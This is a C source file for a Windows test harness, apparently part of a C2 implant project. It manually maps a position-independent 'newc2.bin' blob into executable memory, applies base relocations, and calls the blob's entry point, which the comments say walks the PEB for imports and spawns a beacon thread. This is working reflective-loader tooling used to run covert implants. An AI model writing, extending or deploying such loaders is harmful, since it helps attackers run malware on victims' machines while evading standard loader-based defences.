/*
 * blobtest - minimal reflective-loader harness for the `pic` blob.
 *
 * Stands in for a manual-map loader on Windows: reads a binified newc2.bin,
 * VirtualAllocs it, copies the sections, applies the base relocations with
 * the standard delta = loadBase - ImageBase formula (binify zeroes
 * ImageBase, so the delta reduces to plain loadBase), and calls the entry
 * point (pic_main). The blob resolves its own imports by walking the PEB
 * and spawns its beacon thread, so this harness just needs to keep the
 * process alive afterwards.
 *
 * Usage: blobtest <newc2.bin> [run_seconds]
 *   run_seconds: how long to stay alive after the entry returns (default
 *   15; the beacon checks in on that window). 0 = run until killed.
 *
 * Build (from implant/): make blobtest
 */
#include <windows.h>

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PE_SIG 0x00004550 /* "PE\0\0" */

typedef struct {
    uint8_t  name[8];
    uint32_t vsize;   /* VirtualSize */
    uint32_t vaddr;   /* VirtualAddress */
    uint32_t rawsize; /* SizeOfRawData */
    uint32_t rawoff;  /* PointerToRawData */
    uint32_t reloff;  /* PointerToRelocations */
    uint32_t linoeff; /* PointerToLinenumbers */
    uint16_t nreloc;  /* NumberOfRelocations */
    uint16_t nlnum;   /* NumberOfLinenumbers */
    uint32_t flags;   /* Characteristics */
} sec_hdr; /* exactly 40 bytes; only the first five fields are used */

static uint16_t rd16(const unsigned char *p)
{
    return (uint16_t)(p[0] | (p[1] << 8));
}
static uint32_t rd32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s <newc2.bin> [run_seconds]\n", argv[0]);
        return 2;
    }
    int run_seconds = argc > 2 ? atoi(argv[2]) : 15;

    FILE *fp = fopen(argv[1], "rb");
    if (!fp) {
        perror(argv[1]);
        return 1;
    }
    fseek(fp, 0, SEEK_END);
    long len = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    unsigned char *f = malloc((size_t)len);
    if (!f || fread(f, 1, (size_t)len, fp) != (size_t)len) {
        fprintf(stderr, "short read\n");
        return 1;
    }
    fclose(fp);

    if (len < 64 || f[0] != 'M' || f[1] != 'Z') {
        fprintf(stderr, "not an MZ file\n");
        return 1;
    }
    uint32_t pcoff = rd32(f + 0x3c);
    if (rd32(f + pcoff) != PE_SIG) {
        fprintf(stderr, "missing PE signature\n");
        return 1;
    }
    uint16_t nsec = rd16(f + pcoff + 6);
    uint16_t optsize = rd16(f + pcoff + 20);
    unsigned char *opt = f + pcoff + 24;
    if (rd16(opt) != 0x20b) {
        fprintf(stderr, "expected PE32+ (x64)\n");
        return 1;
    }
    uint64_t imagebase = 0;
    for (int b = 0; b < 8; b++) {
        imagebase |= (uint64_t)opt[24 + b] << (8 * b);
    }
    uint32_t entry_rva = rd32(opt + 16);
    uint32_t size_of_image = rd32(opt + 0x38);
    unsigned char *secoff = opt + optsize;

    /* Locate .reloc (kept by binify; the standard fixup list). */
    const sec_hdr *reloc = NULL;
    for (int i = 0; i < nsec; i++) {
        const sec_hdr *s = (const sec_hdr *)(secoff + i * 40);
        if (!memcmp(s->name, ".reloc", 6)) {
            reloc = s;
        }
    }

    uint8_t *base = VirtualAlloc(NULL, size_of_image, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_EXECUTE_READWRITE);
    if (!base) {
        fprintf(stderr, "VirtualAlloc(%u) failed: %lu\n", size_of_image,
                GetLastError());
        return 1;
    }
    memset(base, 0, size_of_image); /* .bss and section padding */

    /* Copy each section's raw data to its virtual address. */
    for (int i = 0; i < nsec; i++) {
        const sec_hdr *s = (const sec_hdr *)(secoff + i * 40);
        if (s->rawsize && s->rawoff + s->rawsize <= (uint32_t)len) {
            memcpy(base + s->vaddr, f + s->rawoff, s->rawsize);
        }
    }

    /* Apply base relocations: the textbook reflective-loader loop. */
    uint64_t delta = (uint64_t)(uintptr_t)base - imagebase;
    if (reloc) {
        unsigned char *p = base + reloc->vaddr;
        unsigned char *end = p + reloc->vsize;
        while (p + 8 <= end) {
            uint32_t page_rva = rd32(p);
            uint32_t bsize = rd32(p + 4);
            if (bsize < 8 || p + bsize > end) {
                fprintf(stderr, "truncated relocation block\n");
                return 1;
            }
            uint32_t n = (bsize - 8) / 2;
            const uint16_t *ents = (const uint16_t *)(p + 8);
            for (uint32_t i = 0; i < n; i++) {
                uint32_t type = ents[i] >> 12;
                uint8_t *addr = base + page_rva + (ents[i] & 0xFFF);
                if (type == 3) { /* DIR32 */
                    *(uint32_t *)addr += (uint32_t)delta;
                } else if (type == 10) { /* DIR64 */
                    *(uint64_t *)addr += delta;
                }
                /* type 0 (padding) and anything else: nothing to do. */
            }
            p += bsize;
        }
    }

    printf("mapped %s: base=%p size=%u entry_rva=0x%x delta=0x%llx\n", argv[1],
           (void *)base, size_of_image, entry_rva, (unsigned long long)delta);
    fflush(stdout);

    typedef void (*entry_fn)(void);
    ((entry_fn)(uintptr_t)(base + entry_rva))();
    printf("entry returned; beacon thread spawned\n");
    fflush(stdout);

    if (run_seconds > 0) {
        Sleep((DWORD)run_seconds * 1000);
    } else {
        for (;;) {
            Sleep(1000);
        }
    }
    return 0;
}